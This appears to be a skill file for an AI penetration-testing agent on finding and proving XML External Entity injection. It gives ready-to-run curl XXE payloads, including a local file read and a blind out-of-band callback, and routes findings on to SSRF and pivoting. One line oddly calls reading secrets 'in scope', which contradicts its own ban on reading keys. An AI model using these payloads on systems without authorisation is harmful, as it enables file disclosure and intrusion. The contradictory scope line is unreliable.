---
name: vuln-xxe
description: "Detect and prove XML External Entity injection across XML, SOAP, SVG, and document-upload parsers: in-band entity probes, out-of-band callbacks for blind XXE, and parameter-entity vectors. Proof-first: callback marker or a harmless system-file read as the default proof. Triggers: 'xxe', 'xml external entity', 'external entity', 'xml injection', 'soap xxe', 'svg xxe', 'blind xxe', 'parameter entity', 'doctype injection'."
attack: [T1190]
cwe: [CWE-611]
wstg: [WSTG-INPV-07]
last_reviewed: 2026-12-15
risk: high
intensity: [stealth, balanced, aggressive]
---

# XML External Entity Injection

Proves that an XML parser resolves attacker-controlled external entities.
The PoC is a callback marker or a harmless system file (`/etc/hostname`) —
reading secrets or pivoting through the parser is in scope.

## Preconditions

- Engagement initialized; target in `scope.txt`
- `engagement-conventions` read — marker is `pwned-<engagement_id>`
- `kratos-tools` sandbox up (`.\kratos.ps1 up`)
- XML-consuming endpoints identified: SOAP APIs, import/export, RSS, SVG uploads, DOCX/XLSX parsers
- An OOB callback domain provisioned for blind cases (`<engagement_id>.<interactsh-domain>`)

## Phases

### Phase 1 — Find XML parsers

Notable surfaces: SOAP endpoints, `Content-Type: application/xml` or `text/xml`,
file importers (SVG, DOCX, XLSX, RSS), SAML assertions, and any "paste XML here"
feature. Note which ones echo parsed values or error messages.

### Phase 2 — In-band probe with the marker

Submit a document that defines an entity rendering the marker, no external fetch:

```bash
# host level: one PowerShell-safe line
docker exec kratos-tools bash -lc 'curl -s -i -X POST https://TARGET/api/xml -H "Content-Type: application/xml" --data-binary "<!DOCTYPE foo [<!ENTITY m \"pwned-ENGID\">]><foo>&m;</foo>" | tee /workspace/logs/vuln-xxe/inband.txt'
```

If `pwned-<engagement_id>` comes back expanded, the parser resolves internal
entities. Next, test external resolution with a harmless file:

```bash
docker exec kratos-tools bash -lc 'curl -s -i -X POST https://TARGET/api/xml -H "Content-Type: application/xml" --data-binary "<!DOCTYPE foo [<!ENTITY x SYSTEM \"file:///etc/hostname\">]><foo>&x;</foo>" | tee /workspace/logs/vuln-xxe/hostname.txt'
```

### Phase 3 — Blind XXE (out-of-band)

```bash
docker exec kratos-tools bash -lc 'curl -s -o /dev/null -X POST https://TARGET/api/xml -H "Content-Type: application/xml" --data-binary "<!DOCTYPE foo [<!ENTITY % p SYSTEM \"http://ENGID.INTERACTSH/x\"> %p;]><foo>test</foo>"'
```

Poll the callback for a DNS/HTTP hit. Parameter entities are often the only
vector inside DTDs; note which form resolves.

### Phase 4 — Alternate encodings and containers

- SVG upload: entity in the `<!DOCTYPE svg [...]>` block, then request the stored asset
- DOCX/XLSX: XML parts inside the archive (only where the upload feature parses them server-side)
- JSON-to-XML bridges: wrap JSON fields that are later parsed as XML

### Phase 5 — Classify and route

In-band file read, OOB callback, or error-based leakage. Blocked by a WAF →
`waf-bypass`. Confirmed parse + no exfil → route to `vuln-ssrf` for the
server-side fetch angle (still marker-only).

## Expected output

- In-band: marker expanded in the response
- File read: `/etc/hostname` content returned (benign)
- Blind: callback captured at the interactsh domain
- Negative: entities rejected or stripped — record it as coverage

## Evidence

`evidence/vuln-xxe-<endpoint>/`: request/response pairs, callback log, and a
README with the payload form used (in-band, parameter entity, SVG).

## PoC

**Marker + harmless file only:**

- `pwned-<engagement_id>` entity expansion
- `file:///etc/hostname` (never `/etc/passwd`, keys, or app configs)
- OOB callback carrying the engagement id

Marker first: prove it, record it, continue as the finding and scope require.

## Continuation

| Capability reached | Route | Condition |
|---|---|---|
| Reading sensitive files (configs, keys, credentials) | `report-generation` as finding | in scope + blast radius noted |
| SSRF through the parser | `vuln-ssrf` | in scope + blast radius noted |
| Billion-laughs / entity expansion DoS | **refused** | never |
| Chaining into an internal service | `net-pivoting-tunnels` | in scope + blast radius noted |

## Next phase

- → `vuln-ssrf` for parser-driven fetches
- → `waf-bypass` when payloads are filtered
- → `report-generation`

## Definition of done

- [ ] XML parser/DTD behaviour probed in-band or OOB callback with a harmless file/entity marker evidenced.
- [ ] Scope-cited evidence under `evidence/` and an entry in `findings.md` (or a recorded negative probe); coverage state updated.

## Limitations

- XML bombs/billion-laughs refused (availability); OOB callbacks need egress/interactsh; modern parsers often disable DTDs.

## References

- PortSwigger — XXE: https://portswigger.net/web-security/xxe
- OWASP — XML External Entity: https://owasp.org/www-community/vulnerabilities/XML_External_Entity_(XXE)_Processing
- red-book Web Pentesting (further reading, not copied): https://red.infiltr8.io/redbook/web-pentesting/
